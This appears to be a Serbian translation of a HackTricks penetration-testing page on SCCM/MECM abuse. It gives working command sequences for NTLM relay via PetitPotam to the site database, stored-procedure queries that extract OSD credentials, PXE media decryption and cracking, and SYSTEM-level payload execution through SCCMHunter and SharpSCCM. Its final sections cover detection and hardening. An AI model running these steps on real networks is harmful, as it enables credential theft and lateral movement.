# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Zloupotreba SCCM-a / MECM-a: tajne smernice i izvršavanje na klijentu

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>Ukratko
Prisiljavanjem **tačke za upravljanje (MP) u okviru System Center Configuration Manager-a (SCCM)** da se autentifikuje preko SMB/RPC-a i **prosleđivanjem** tog NTLM naloga računara ka **bazi podataka lokacije (MSSQL)** , dobijate prava `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Te uloge vam omogućavaju da pozivate skup uskladištenih procedura koje otkrivaju blobove smernica za **primenu operativnog sistema (OSD)** (akreditive naloga za mrežni pristup, promenljive sekvence zadataka itd.).  Blobovi su kodirani heksadecimalno/šifrovani, ali se mogu dekodirati i dešifrovati pomoću alata **PXEthief**, čime se dobijaju tajne u otvorenom tekstu.<sup>[[2]](#references)</sup>

Lanac napada na visokom nivou:
1. Otkrijte MP i bazu podataka lokacije ↦ neautentifikovana HTTP krajnja tačka `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Pokrenite `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Prisilite MP pomoću alata **PetitPotam**, PrinterBug, DFSCoerce itd.
4. Povežite se preko SOCKS proksija pomoću `mssqlclient.py -windows-auth` kao prosleđeni nalog **<DOMAIN>\\<MP-host>$** .
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (ili `MP_GetPolicyBodyAfterAuthorization`)
6. Uklonite BOM `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Tajne kao što su `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` itd. dobijaju se bez pristupa PXE-u ili klijentima.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Nabrajanje neautentifikovanih krajnjih tačaka MP-a
ISAPI proširenje MP-a **GetAuth.dll** izlaže nekoliko parametara za koje nije potrebna autentifikacija (osim ako lokacija koristi isključivo PKI):<sup>[[1]](#references)</sup>

| Parametar | Svrha |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Vraća javni ključ sertifikata za potpisivanje lokacije + GUID-ove uređaja *x86* / *x64* **All Unknown Computers** . |
| `MPLIST` | Prikazuje sve tačke za upravljanje na lokaciji. |
| `SITESIGNCERT` | Vraća sertifikat za potpisivanje primarne lokacije (identifikujte server lokacije bez LDAP-a). |

Preuzmite GUID-ove koji će služiti kao **clientID** za naredne upite bazi podataka:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Prosleđivanje naloga računara MP-a ka MSSQL-u
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Kada se aktivira prisilna autentifikacija, trebalo bi da vidite nešto poput sledećeg:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Identifikovanje OSD smernica pomoću uskladištenih procedura
Povežite se preko SOCKS proksija (podrazumevani port je 1080):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Pređite na DB **CM_<SiteCode>** (koristite trocifrenu šifru lokacije, npr. `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Pronalaženje GUID-ova nepoznatih računara (opciono)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Prikaz dodeljenih smernica
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Svaki red sadrži `PolicyAssignmentID`,`Body` (heksadecimalno), `PolicyID`, `PolicyVersion`.

Usredsredite se na smernice:
* **NAAConfig** – akreditivi naloga za mrežni pristup
* **TS_Sequence** – promenljive niza zadataka (OSDJoinAccount/Password)
* **CollectionSettings** – može da sadrži naloge za pokretanje kao drugi korisnik

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Preuzimanje celog tela
Ako već imate `PolicyID` i `PolicyVersion`, možete da preskočite zahtev za clientID pomoću:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> VAŽNO: U SSMS-u povećajte „Maximum Characters Retrieved” (>65535) ili će blob biti skraćen.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Dekodiranje i dešifrovanje bloba
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Primer oporavljenih tajni:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Relevantne SQL uloge i procedure
Nakon prosleđivanja, prijava se mapira na:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Ove uloge omogućavaju izvršavanje desetina procedura, a ključne koje se koriste u ovom napadu su:

| Uskladištena procedura | Svrha |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Prikazuje smernice primenjene na `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Vraća celo telo smernice. |
| `MP_GetListOfMPsInSiteOSD` | Vraća se putem putanje `MPKEYINFORMATIONMEDIA`. |

Celu listu možete pregledati pomoću:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Prikupljanje PXE medija za pokretanje (SharpPXE)
* **PXE одговор преко UDP/4011**: пошаљите PXE захтев за покретање на Distribution Point конфигурисан за PXE. Одговор proxyDHCP-а открива путање за покретање, као што су `SMSBoot\\x64\\pxe\\variables.dat` (шифрована конфигурација) и `SMSBoot\\x64\\pxe\\boot.bcd`, као и опциони шифровани кључни блок.<sup>[[4]](#references)</sup>
* **Преузимање артефаката за покретање преко TFTP-а**: користите добијене путање да преузмете `variables.dat` преко TFTP-а (без аутентификације). Датотека је мала (неколико KB) и садржи шифроване променљиве медијума.
* **Дешифровање или пробијање**:
  - Ако одговор садржи кључ за дешифровање, проследите га алату **SharpPXE** да директно дешифрује `variables.dat`.
  - Ако кључ није обезбеђен (PXE медијум је заштићен прилагођеном лозинком), SharpPXE генерише хеш компатибилан са алатом **Hashcat** у формату `$sccm$aes128$...`, који се може офлајн пробијати. Након опоравка лозинке, дешифрујте датотеку.
* **Рашчлањивање дешифрованог XML-а**: променљиве у отвореном тексту садрже метаподатке SCCM постављања (**URL Management Point-а**, **код локације**, GUID-ове медијума и друге идентификаторе). SharpPXE их рашчлањује и исписује спремну за покретање **SharpSCCM** команду са унапред попуњеним GUID/PFX/параметрима локације за накнадну злоупотребу.
* **Предуслови**: потребни су само мрежна доступност PXE слушаоца (UDP/4011) и TFTP-а; нису потребне локалне администраторске привилегије.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Извршавање SCCM клијента за латерално кретање

Ово је **злоупотреба легитимног овлашћења за постављање**, а не SCCM рањивост која не захтева аутентификацију: оператер већ мора имати улогу која може да поставља апликације или креира/одобрава клијентске скрипте (или да контролише компоненту/налог са тим правима). Добијено извршавање може да се покрене као пријављени корисник или као `SYSTEM`, што компромитовану SCCM контролну раван чини средством за латерално кретање са великим последицама.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Клијентске скрипте помоћу SCCMHunter-а

Након повезивања са сервером локације преко алата [SCCMHunter](https://github.com/garrettfoster13/sccmhunter), разрешите циљ у његов SCCM ID ресурса, уђите у његов контекст и пошаљите PowerShell скрипту. Алат може да креира, одобри и изврши привремену SCCM скрипту, преузме њен резултат и уклони је; на локацијама које забрањују аутору да одобри сопствену скрипту потребни су засебни акредитиви за одобравање.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

Уобичајена хијерархија процеса на клијенту је `CcmExec.exe -> PowerShell.exe`. Ако скрипта уписује преко `$env:USERPROFILE`, а резултат се налази испод `C:\Windows\System32\config\systemprofile`, изабрани контекст извршавања био је `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Постављање апликације помоћу SharpSCCM-а

Алат [SharpSCCM](https://github.com/Mayyhem/SharpSCCM) може да креира привремену апликацију/постављање за уређај и изврши команду, локалну путању или UNC путању. `-s` бира контекст `SYSTEM`; без њега, `exec` подразумевано користи пријављеног корисника. Путања већ мора бити доступна изабраном циљу/контексту.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

Извршавање апликације има другачију хијерархију процеса од функције клијентских скрипти. `CcmExec.exe` прима смернице и користи `CITaskMgr.dll` да пошаље асинхрони локални WMI захтев; већ покренути `WmiPrvSE.exe`, који хостује SCCM добављача, креира процес. Због тога детектор ограничен на `CcmExec.exe -> PowerShell.exe` не открива извршавање путем постављања апликација.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

Захтев садржи `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` и `SessionId`. `AppProvider.dll` чита те улазне податке, разрешава synclet за постављање и долази до `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; SCCM омотач у `ccmcore.dll` затим креира процес. То објашњава зашто се као родитељски процес корисног терета бележи `WmiPrvSE.exe`, а не `CcmExec.exe`.<sup>[[7]](#references)</sup>

> **Савет за обрнути инжењеринг:** у 64-битном COM позиву декомпајлираном као `(**(code **)(*services + 0xc8))(services, ...)`, поделите бајтни померај величином показивача: `0xc8 / 8 = 25`. Мапирањем слота 25 у `IWbemServices` идентификује се `ExecMethodAsync`, који се одмах враћа, док WMI прослеђује захтев добављачу.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Potraga kroz izvršavanje aplikacija i paketa

Povežite **učitavanje modula sa kreiranjem procesa**, umesto da se oslanjate samo na nazive nadređenih procesa. Kada je omogućena telemetrija Sysmon Image Load, pronađite instance procesa `WmiPrvSE.exe` koje učitavaju `C:\Windows\CCM\AppProvider.dll`, a zatim povežite `ProcessGuid` tog procesa sa kasnijim događajima kreiranja procesa čiji se `ParentProcessGuid` podudara. Grupišite podređenu sliku i komandnu liniju na svim krajnjim tačkama: korisno je dati prednost sadržaju koji je primećen na samo nekoliko klijenata u odnosu na uobičajeni pokretač primene. Retkost je heuristika, a ne dokaz — postoje legitimne jednokratne primene, a napadač može da primeni sadržaj široko.<sup>[[7]](#references)</sup>

Pri uspostavljanju osnovnih vrednosti uzmite u obzir sledeće slepe tačke:<sup>[[7]](#references)</sup>

- x86 aplikacija može da proizvede `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` umesto direktnog podređenog procesa aplikacije.
- Primena **paketa** može u potpunosti da zaobiđe `WmiPrvSE.exe`: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Primena aplikacije može namerno da pokrene PowerShell, čime se dobija `WmiPrvSE.exe -> PowerShell.exe`; evidentiranje blokova PowerShell skripti (ID događaja `4104`) i dalje je korisno za pronalaženje sadržaja skripte.

Na klijentima prikupite `C:\Windows\CCM\Logs\AppEnforce.log` radi detalja o sprovođenju instalacije/deinstalacije aplikacije. `execmgr.log` beleži pakete i sekvence zadataka, zato prikupite oba kada istražujete puteve primene aplikacija i paketa.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Otkrivanje i ojačavanje bezbednosti
1. **Nadgledajte prijave MP-a** – prijava bilo kog računarskog naloga MP-a sa IP adrese koja nije adresa njegovog hosta ≈ relaying.<sup>[[1]](#references)</sup>
2. Omogućite **proširenu zaštitu za autentifikaciju (EPA)** u bazi podataka sajta (`PREVENT-14`).
3. Onemogućite neiskorišćeni NTLM, nametnite SMB potpisivanje, ograničite RPC (
   iste mere ublažavanja koje se koriste protiv `PetitPotam`/`PrinterBug`).
4. Ojačajte komunikaciju MP ↔ DB pomoću IPSec-a / uzajamnog TLS-a.
5. **Ograničite izloženost PXE-a** – ograničite UDP/4011 i TFTP zaštitnim zidom na pouzdane VLAN-ove, zahtevajte PXE lozinke i upozoravajte na preuzimanja putem TFTP-a sa putanje `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Pogledajte i
* Osnove NTLM relaying napada:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Zloupotreba MSSQL-a i aktivnosti nakon eksploatacije:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura
- [1] [Želim da razgovaram sa vašim menadžerom: krađa tajni putem releja upravljačke tačke](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 i ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [Razotkrivanje izvršavanja SCCM aplikacija](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [Metoda IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Referenca na datoteku evidencije – Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
